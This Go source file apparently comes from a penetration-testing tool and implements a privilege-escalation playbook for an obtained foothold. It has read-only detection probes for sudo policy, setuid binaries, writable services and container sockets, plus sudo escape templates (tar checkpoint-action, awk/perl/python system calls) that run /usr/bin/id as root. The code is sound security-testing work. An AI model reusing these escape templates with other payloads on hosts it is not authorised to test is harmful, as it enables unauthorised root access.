package postfoothold

// privesc.go — THE PRIVILEGE-ESCALATION PLAYBOOK (armada item F6).
//
// It lives in this package, not beside it, so that it REUSES F4's machinery
// rather than growing a second copy of it: the same Budget, the same
// SafeAbsPath/SafeFileName sanitisers for anything the target said, the same
// isReadOnlyProbe predicate for every detection probe, the same ParseIdentity
// and ParseSudoBinaries. A parallel set of those rules is how one of them comes
// to disagree with the others.
//
// WHAT MAKES THIS DIFFERENT FROM F4, AND WHY IT IS WRITTEN DOWN
// -------------------------------------------------------------
// F4 reports what the host PRINTED. This item is allowed, under conditions, to
// USE one of those disclosures — which means it can produce the one claim this
// repository is most afraid of: "privilege escalation is available here". Four
// rules therefore govern the whole file.
//
//  1. DETECT, DO NOT ESCALATE, unless escalation is what was asked for. The
//     detection half is read-only and is the default. Using a candidate path is
//     opt-in per run (PrivEscOptions.Validate) and capped.
//
//  2. A CANDIDATE IS NOT A FINDING OF ESCALATION. A disclosed `NOPASSWD` row, a
//     setuid binary, a group-writable unit file, a docker socket: each is
//     evidence a path MAY exist. None is evidence it works. Every one of them is
//     reported at INFO, Validated=false, with the reason it was not confirmed.
//     docs/PRECISION.md: the obvious trap here is reading "sudo -l shows an
//     entry" as "privilege escalation available", and the realshell lab is a
//     live example of an entry that discloses a policy and escalates nothing.
//
//  3. TWO-SIDED CONFIRMATION, with the discriminator on a channel a refusal
//     cannot imitate. For the exec class that channel is DID THE PRIVILEGE
//     ACTUALLY CHANGE, read back by a SEPARATE later command (`id`), not
//     inferred from the escalation command's own output — the lab's own tar
//     escape prints `uid=0(root)` in its output, and a hardened sudo that quoted
//     the command it refused could print the same bytes. A control attempt that
//     SHOULD FAIL runs first, against a binary the disclosed policy did NOT
//     name, and its readback must be unchanged. If the readback says root after
//     the control, the channel cannot discriminate and NOTHING is claimed.
//
//  4. A CONTROL THAT CANNOT BE CONSTRUCTED IS NOT A CONTROL. A policy that
//     permits everything (`NOPASSWD: ALL`) leaves no binary to build a negative
//     out of, so the exec class is refused there rather than claimed. That
//     sentence is lifted from docs/PRECISION.md on purpose.
//
// The escalation payload is `/usr/bin/id` and only ever `/usr/bin/id`. The
// playbook escalates to ask who it is and then stops: it does not open a root
// shell, add a key, read a file it was not pointed at, or persist anything.

import (
	"fmt"
	"regexp"
	"sort"
	"strings"
)

// PrivEscCheck is one of the four questions F6 asks of a foothold. The order
// here is the order they run in.
type PrivEscCheck string

const (
	// CheckSudo: what this account may run as root without a password.
	CheckSudo PrivEscCheck = "sudo"
	// CheckSUID: setuid/setgid binaries in the standard binary directories.
	CheckSUID PrivEscCheck = "suid"
	// CheckService: unit files and init scripts a non-root account can rewrite.
	CheckService PrivEscCheck = "service"
	// CheckToken: a handle whose mere possession is root — a container runtime
	// socket, a file capability, a privileged group.
	CheckToken PrivEscCheck = "token"
)

// PrivEscChecks returns every check in run order. Callers derive their totals
// from this rather than writing the count down twice.
func PrivEscChecks() []PrivEscCheck {
	return []PrivEscCheck{CheckSudo, CheckSUID, CheckService, CheckToken}
}

// ParsePrivEscChecks resolves a comma-separated check list. Empty means every
// check; an unknown name is an error rather than a silent omission, for the
// same reason ParsePhases refuses one — a typo that quietly checks less than
// the operator asked for leaves an invisible gap in the report.
func ParsePrivEscChecks(s string) ([]PrivEscCheck, error) {
	s = strings.TrimSpace(s)
	if s == "" {
		return PrivEscChecks(), nil
	}
	known := map[string]PrivEscCheck{}
	for _, c := range PrivEscChecks() {
		known[string(c)] = c
	}
	seen := map[PrivEscCheck]bool{}
	var out []PrivEscCheck
	for _, part := range strings.Split(s, ",") {
		n := strings.ToLower(strings.TrimSpace(part))
		if n == "" {
			continue
		}
		c, ok := known[n]
		if !ok {
			names := make([]string, 0, len(known))
			for _, q := range PrivEscChecks() {
				names = append(names, string(q))
			}
			return nil, fmt.Errorf("unknown priv-esc check %q (have: %s)",
				part, strings.Join(names, ", "))
		}
		if !seen[c] {
			seen[c] = true
			out = append(out, c)
		}
	}
	if len(out) == 0 {
		return PrivEscChecks(), nil
	}
	sort.SliceStable(out, func(i, j int) bool {
		return privEscRank(out[i]) < privEscRank(out[j])
	})
	return out, nil
}

func privEscRank(c PrivEscCheck) int {
	for i, q := range PrivEscChecks() {
		if q == c {
			return i
		}
	}
	return len(PrivEscChecks())
}

// PrivEscProbe is one DETECTION command. Every one of them is read-only on the
// target and passes isReadOnlyProbe — asserted by a test over this whole list,
// because "detect, do not escalate" rests on it.
type PrivEscProbe struct {
	ID      string
	Check   PrivEscCheck
	Command string
	Why     string
}

// privescPlaybook is THE detection list. Adding a probe here is the only way to
// widen what F6 looks at, which is the point: the widening shows up in a diff.
var privescPlaybook = []PrivEscProbe{
	// ---- identity: the denominator for every claim below ------------------
	{ID: "pe-identity", Check: CheckSudo, Command: "id",
		Why: "the uid this foothold runs as, from the host itself. Every escalation claim in this " +
			"report is a statement that THIS number changed, so it is read before anything is tried"},

	// ---- sudo ------------------------------------------------------------
	{ID: "pe-sudo-policy", Check: CheckSudo, Command: "sudo -n -l",
		Why: "ask the host which binaries this user may run as root without a password. -n so a " +
			"password prompt cannot hang the session. This is a DISCLOSED policy, not a held privilege"},

	// ---- suid ------------------------------------------------------------
	{ID: "pe-suid", Check: CheckSUID,
		Command: "find /usr/bin /usr/sbin /bin /sbin -perm -4000 -type f 2>/dev/null",
		Why: "setuid-root binaries in the standard binary directories. Bounded to those four " +
			"directories on purpose: `find /` on a client host is a different kind of action"},
	{ID: "pe-sgid", Check: CheckSUID,
		Command: "find /usr/bin /usr/sbin /bin /sbin -perm -2000 -type f 2>/dev/null",
		Why:     "setgid binaries, which escalate to a group rather than to root and are the quieter half of the same class"},

	// ---- writable services ----------------------------------------------
	{ID: "pe-units", Check: CheckService, Command: "ls -la /etc/systemd/system 2>/dev/null",
		Why: "the unit directory with its modes: a unit file this account can rewrite is a command " +
			"the next restart runs as root. The modes are what decides it, so the long listing is the probe"},
	{ID: "pe-initd", Check: CheckService, Command: "ls -la /etc/init.d 2>/dev/null",
		Why: "the same question for a sysv host, where the init script is a shell script root runs"},
	{ID: "pe-cron", Check: CheckService, Command: "ls -la /etc/cron.d /etc/crontab 2>/dev/null",
		Why: "a writable cron entry is the same escalation with a timer instead of a restart"},

	// ---- token abuse -----------------------------------------------------
	{ID: "pe-sockets", Check: CheckToken,
		Command: "ls -la /var/run/docker.sock /run/docker.sock /var/run/containerd/containerd.sock 2>/dev/null",
		Why: "a container runtime socket this account can write to is root on the host, with no " +
			"exploit involved: the daemon on the other end runs as root and will start a container for anyone"},
	{ID: "pe-caps", Check: CheckToken, Command: "getcap -r /usr/bin /usr/sbin 2>/dev/null",
		Why: "file capabilities are the modern, invisible half of setuid: cap_setuid or cap_dac_read_search " +
			"on an ordinary binary is an escalation that `find -perm -4000` cannot see"},
}

// PrivEscPlaybook returns the declared detection probes, filtered to the given
// checks. The returned slice is a copy, so a caller cannot mutate the playbook.
func PrivEscPlaybook(checks ...PrivEscCheck) []PrivEscProbe {
	want := map[PrivEscCheck]bool{}
	if len(checks) == 0 {
		for _, c := range PrivEscChecks() {
			want[c] = true
		}
	} else {
		for _, c := range checks {
			want[c] = true
		}
	}
	out := make([]PrivEscProbe, 0, len(privescPlaybook))
	for _, p := range privescPlaybook {
		// pe-identity is the denominator for every claim and runs whatever the
		// operator narrowed the playbook to. Without it there is no baseline
		// uid, and without a baseline there is no two-sided test at all.
		if p.ID == "pe-identity" || want[p.Check] {
			out = append(out, p)
		}
	}
	return out
}

// DefaultMaxValidations caps how many candidate paths one run may USE. It is
// small because using one is an action on a client host, not a probe: two is
// enough to confirm a path and to show a second one was considered, and the cap
// is enforced in RunPrivEsc with a test on it.
const DefaultMaxValidations = 2

// ---- the escalation vectors ----------------------------------------------
//
// Two classes, and the difference between them is the capability they would
// prove, not the severity they would read well at:
//
//	execVectors    a binary that can be made to RUN a command as root. Proving
//	               it means proving the uid changed.
//	readVectors    a binary that can be made to READ a file as root. Proving it
//	               means proving a file unreadable without it came back. It does
//	               NOT change the uid, and a run that claimed it did would be
//	               claiming a boundary it never crossed.
//
// Every template is literal except for the binary's own absolute path, which
// must pass SafeAbsPath, and whose basename must be a key below. The payload is
// the fixed string execPayload. Nothing a target said reaches a command except
// an absolute path that matched the sanitiser.

// execPayload is the ONLY thing the playbook will run as root: an identity
// readback. It is not a shell, it writes nothing and it persists nothing.
const execPayload = "/usr/bin/id"

// execVectors maps a binary basename to the argv tail that makes it run
// execPayload. The %s is execPayload and nothing else is substituted.
var execVectors = map[string]string{
	"tar":     "-cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=%s",
	"env":     "%s",
	"sh":      "-c %s",
	"bash":    "-c %s",
	"awk":     "'BEGIN{system(\"%s\")}'",
	"perl":    "-e 'system(\"%s\")'",
	"python":  "-c 'import os;os.system(\"%s\")'",
	"python3": "-c 'import os;os.system(\"%s\")'",
}

// readVectors are the binaries whose whole job is to print a file. The argv is
// just the path.
var readVectors = map[string]bool{
	"cat": true, "head": true, "tail": true, "more": true, "less": true,
	"od": true, "xxd": true, "base64": true,
}

// controlBinaries are the binaries the NEGATIVE control is built from: ordinary,
// harmless, present on essentially every host, and — this is the point — NOT in
// the policy under test. The control is `sudo -n <one of these> <payload>`,
// which should be refused; if the identity readback says root afterwards, the
// readback channel cannot tell an escalation from a refusal and the run claims
// nothing.
var controlBinaries = []string{"/bin/true", "/usr/bin/true", "/bin/echo", "/usr/bin/echo"}

// BuildExecVector returns the escalation command for a disclosed binary, and
// false when the binary is not one this playbook knows how to use. bin must be
// an absolute path that already passed SafeAbsPath.
func BuildExecVector(bin string) (string, bool) {
	bin = strings.TrimSpace(bin)
	if !SafeAbsPath(bin) {
		return "", false
	}
	tail, ok := execVectors[baseName(bin)]
	if !ok {
		return "", false
	}
	return "sudo -n " + bin + " " + fmt.Sprintf(tail, execPayload), true
}

// BuildReadVector returns the "read a file as root" command for a disclosed
// binary and a disclosed path. Both must pass SafeAbsPath; the binary's
// basename must be a readVector.
func BuildReadVector(bin, path string) (string, bool) {
	bin, path = strings.TrimSpace(bin), strings.TrimSpace(path)
	if !SafeAbsPath(bin) || !SafeAbsPath(path) {
		return "", false
	}
	if !readVectors[baseName(bin)] {
		return "", false
	}
	return "sudo -n " + bin + " " + path, true
}

// BuildControlVector returns the control attempt for the exec class: the same
// shape, against a binary the policy did not name. It returns false when no
// control can be constructed — which is what a policy permitting EVERYTHING
// produces, and is a refusal to claim rather than a claim without a control.
func BuildControlVector(policy []string) (string, bool) {
	named := map[string]bool{}
	for _, p := range policy {
		p = strings.TrimSpace(p)
		named[p] = true
		named[baseName(p)] = true
		if strings.EqualFold(p, "ALL") {
			// A policy that permits everything permits the control too, so
			// there is no negative to build. docs/PRECISION.md: a control that
			// cannot be constructed is not a control.
			return "", false
		}
	}
	for _, c := range controlBinaries {
		if named[c] || named[baseName(c)] {
			continue
		}
		return "sudo -n " + c + " " + execPayload, true
	}
	return "", false
}

// IsDeclaredEscalation reports whether a command is one of the three shapes
// this playbook is allowed to issue that are NOT read-only: an exec vector, a
// read vector, or the control. It is the escalating half's equivalent of
// isReadOnlyProbe, and it fails closed by RECONSTRUCTION — a command is
// accepted only when it is byte-identical to something Build*Vector would have
// produced from its own parts. There is therefore no shape to smuggle past it.
func IsDeclaredEscalation(cmd string) bool {
	f := strings.Fields(strings.TrimSpace(cmd))
	if len(f) < 3 || f[0] != "sudo" || f[1] != "-n" {
		return false
	}
	bin := f[2]
	if c, ok := BuildExecVector(bin); ok && c == strings.TrimSpace(cmd) {
		return true
	}
	if len(f) == 4 {
		if c, ok := BuildReadVector(bin, f[3]); ok && c == strings.TrimSpace(cmd) {
			return true
		}
		if f[3] == execPayload {
			for _, cb := range controlBinaries {
				if bin == cb {
					return true
				}
			}
		}
	}
	return false
}

// baseName is the last path element, without importing path/filepath for a
// rule that must behave identically whatever this binary was built for: the
// TARGET is a unix host regardless.
func baseName(p string) string {
	if i := strings.LastIndex(p, "/"); i >= 0 {
		return p[i+1:]
	}
	return p
}

// ---- parsing the detection output ----------------------------------------

// SudoRow is one row of a `sudo -l` policy: the binary and, when the row named
// one, the single fixed argument it is allowed to be given.
type SudoRow struct {
	// Binary is the command the row permits ("ALL" when the row permits
	// everything, which names no binary at all).
	Binary string
	// Arg is the one fixed argument the row pinned, or "" for a bare binary.
	// `(root) NOPASSWD: /bin/cat /root/.pivot-token` is the realistic shape of
	// a careless entry, and the path is the thing that makes it exploitable.
	Arg string
}

// ParseSudoRows reads `sudo -l` output into rows. It reuses the same NOPASSWD
// regexp ParseSudoBinaries uses, then takes the rest of the line as the pinned
// argument when there is exactly one and it is an absolute path. Anything else
// is dropped: a row this playbook cannot read precisely is a row it does not
// act on.
func ParseSudoRows(out string) []SudoRow {
	var rows []SudoRow
	seen := map[string]bool{}
	for _, line := range strings.Split(out, "\n") {
		line = strings.TrimRight(line, "\r")
		m := reNoPasswd.FindStringSubmatch(line)
		if m == nil {
			continue
		}
		bin := strings.TrimSpace(m[1])
		if bin == "" {
			continue
		}
		rest := strings.Fields(strings.TrimSpace(line[strings.Index(line, bin)+len(bin):]))
		arg := ""
		if len(rest) == 1 && SafeAbsPath(rest[0]) {
			arg = rest[0]
		}
		k := bin + "\x00" + arg
		if seen[k] {
			continue
		}
		seen[k] = true
		rows = append(rows, SudoRow{Binary: bin, Arg: arg})
	}
	sort.SliceStable(rows, func(i, j int) bool {
		if rows[i].Binary != rows[j].Binary {
			return rows[i].Binary < rows[j].Binary
		}
		return rows[i].Arg < rows[j].Arg
	})
	return rows
}

// ParseSUIDPaths reads a `find -perm -4000` dump: one absolute path per line.
// A line that is not a plain absolute path is dropped — the playbook reports
// paths it could sanitise, and a path it could not is not evidence of anything.
func ParseSUIDPaths(out string) []string {
	var paths []string
	seen := map[string]bool{}
	for _, line := range strings.Split(out, "\n") {
		p := strings.TrimSpace(strings.TrimRight(line, "\r"))
		if p == "" || seen[p] || !SafeAbsPath(p) {
			continue
		}
		seen[p] = true
		paths = append(paths, p)
	}
	sort.Strings(paths)
	return paths
}

// WritableEntry is one line of an `ls -l` listing whose mode says a non-owner
// can write it.
type WritableEntry struct {
	Mode string
	Name string
	Line string
}

// ParseWorldWritable reads an `ls -l` dump and returns the entries whose mode
// grants write to GROUP or OTHER. The decision is the MODE STRING, which the
// host printed, and not the filename: a unit called "deploy.service" is not
// interesting because of its name.
//
// It is deliberately conservative. Group-write is only an escalation if the
// foothold is in that group, and this parse cannot know that — so the entry is
// reported as a CANDIDATE with that caveat attached, never as a path.
func ParseWorldWritable(out string) []WritableEntry {
	var out2 []WritableEntry
	for _, line := range strings.Split(out, "\n") {
		line = strings.TrimRight(line, "\r")
		f := strings.Fields(line)
		if len(f) < 9 {
			continue
		}
		mode := f[0]
		if len(mode) < 10 {
			continue
		}
		switch mode[0] {
		case '-', 'd', 'l':
		default:
			continue
		}
		// mode[5] is group-write, mode[8] is other-write.
		if mode[5] != 'w' && mode[8] != 'w' {
			continue
		}
		name := f[len(f)-1]
		if name == "." || name == ".." {
			continue
		}
		out2 = append(out2, WritableEntry{Mode: mode, Name: name, Line: strings.TrimSpace(line)})
	}
	return out2
}

// reFileMode is a long-listing mode column: a type character and nine
// permission bits, as ls renders them.
var reFileMode = regexp.MustCompile(`^[-dlbcsp][-rwxsStT]{9}[.+]?$`)

// ParseTokenHandles reads the socket/capability probes and returns the lines
// that named a REAL handle. It is positive-matching on purpose: a line only
// qualifies when it is a long listing whose mode column parses and which names
// an absolute path, or a getcap row naming a capability. Everything else is
// dropped — including, importantly, the shell's own "not found" and the
// application's error text, which an earlier version of this parse happily
// reported as a priv-esc candidate. A candidate minted out of an error message
// is a small false positive, and a small one is still one.
func ParseTokenHandles(out string) []string {
	var lines []string
	for _, line := range strings.Split(out, "\n") {
		t := strings.TrimSpace(strings.TrimRight(line, "\r"))
		if t == "" || strings.HasPrefix(t, "total ") || !strings.Contains(t, "/") {
			continue
		}
		f := strings.Fields(t)
		switch {
		case len(f) >= 9 && reFileMode.MatchString(f[0]) && strings.HasPrefix(f[len(f)-1], "/"):
			// an ls -l row for one of the fixed socket paths
		case strings.Contains(strings.ToLower(t), "cap_") && strings.HasPrefix(f[0], "/"):
			// a getcap row: "/usr/bin/foo cap_setuid=ep"
		default:
			continue
		}
		lines = append(lines, t)
	}
	return lines
}

// PrivilegedGroups are the group names whose membership is effectively root on
// an ordinary Linux host. Membership is read from the identity probe's own
// output, which is the host's answer and not an assumption.
var PrivilegedGroups = []string{"sudo", "wheel", "admin", "adm", "docker", "lxd", "lxc", "disk", "shadow"}

// ParsePrivilegedGroups returns the privileged groups an `id` line named.
func ParsePrivilegedGroups(idLine string) []string {
	low := strings.ToLower(idLine)
	var got []string
	for _, g := range PrivilegedGroups {
		// `groups=1001(svc-deploy),999(docker)` — match the parenthesised name
		// so "admin" does not match "administrators-readonly".
		if strings.Contains(low, "("+g+")") {
			got = append(got, g)
		}
	}
	sort.Strings(got)
	return got
}

// LooksLikeRefusal reports whether an output is a recognisable refusal. It is a
// BELT, never the discriminator: every vocabulary list is blind to N4 (a
// rejection with no distinguishing words at all), so no verdict in this file is
// decided by this function alone.
func LooksLikeRefusal(out string) bool {
	low := strings.ToLower(out)
	for _, s := range []string{
		"permission denied", "not allowed", "no such file", "command not found",
		"not found", "sorry, user", "operation not permitted", "must be setuid",
		"a password is required", "may not run", "usage:",
	} {
		if strings.Contains(low, s) {
			return true
		}
	}
	return false
}
